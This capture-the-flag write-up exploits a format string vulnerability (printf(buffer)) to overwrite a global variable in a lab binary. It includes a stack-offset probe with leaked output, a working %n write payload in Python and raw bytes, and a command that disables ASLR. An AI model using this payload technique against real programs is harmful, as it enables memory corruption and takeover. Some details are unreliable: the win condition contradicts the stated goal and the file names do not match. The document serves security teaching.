# Challenge `Write specific value` writeup

- **Vulnerability**: What type of vulnerability is being exploited
  - Format String Injection: Uncontrolled user input.

- **Where**: Where is the vulnerability present
  - The `vuln` function, *Specifically, the line: `printf(buffer);*`

- **Impact**: What results of exploiting this vulnerability
  - Arbitrary Memory Write (and Read). Allows an attacker to overwrite global variables (like `target`) to modify program flow and retrieve the flag.

- **NOTE**: Any other observation
  - This is only possible because the binary was compiled with ASLR disabled (`echo 0 | sudo tee /proc/sys/kernel/randomize_va_space`), but the binary itself is not PIE (Position Independent Executable), meaning global variable addresses are static.

## Steps to reproduce

1. **Analyze the Source Code**:
  The source code provided in `03_write.c` shows a clear format string vulnerability:

  ```c
  void vuln() {
      char buffer[BUFFER_LEN] = {0};
      read(0, buffer, BUFFER_LEN-1);
      printf(buffer); // VULNERABILITY: User input passed directly to printf

      if (target != 327) {
          // Win condition
      }
  }

  ```

  The goal is to change the global variable `target` (initially 0) to 327.

2. **Locate the Target Address**:
  Since the binary is not PIE and ASLR is disabled for the system, we can find the static address of the `target` variable using `gdb`.
  Running `gdb ./04_match_value` and executing `p &target` revealed the address: `0x804c040`.

3. **Determine the Stack Offset**:
  To write to this address, we first need to know where our input buffer is located relative to the stack arguments of `printf`. We sent a probe string:
  ```text
  AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x
  ```
  The output was:
  ```text
  AAAA.ff86433c.0000007f.08049343.00000000.f63d4e2e.f7facc28.41414141.3830252e
  ```
  The value `41414141` (hex for "AAAA") appeared as the **7th** output. This confirms our buffer starts at the 7th argument offset.
  
4. **Construct the Exploit Payload**:
  We need to modify the `target` variable to equal exactly **327**. Since `%n` writes the *number of characters printed so far*, our payload must print exactly 327 characters before triggering `%n`.

  We need 327 characters but the adress is already 4 bytes long, so in total the padding should be 323.

  * **How the padding is done**:
    Instead of sending 323 "A"s (which is long and messy), we use a width specifier: `%1$323x`.
    * `%1$`: Selects the 1st argument on the stack (arbitrary data).
    * `323x`: Prints that argument in Hex, padded with spaces until it is **323 characters wide**.

  * **The Write Trigger**:
    * `%7$n`: Writes the current character count (which is now 327) to the address located at the 7th argument (our `target` address).

  **Payload Structure:**
    `[Address of Target]` + `[Padding to reach 327]` + `[Write to Target]`

  **Python Representation:**
    ```python
    # 1. Address (4 bytes)
    part1 = p32(target_addr) 
    
    # 2. Padding (Prints 323 chars)
    part2 = b"%1$323x"
    
    # 3. Writes count to address at offset 7
    part3 = b"%7$n"
    
    payload = part1 + part2 + part3
    ```
  
  **Raw Bytes Logic:**
    `\x40\xc0\x04\x08` + `%1$323x` + `%7$n`
    
5. **Attack**:
  Now we just need to connect to the server and send the payload, which hopefully it should rewrite the the value 327 to the `target`, allowing us to have access to the flag.

[(POC)](write_specific_value.py)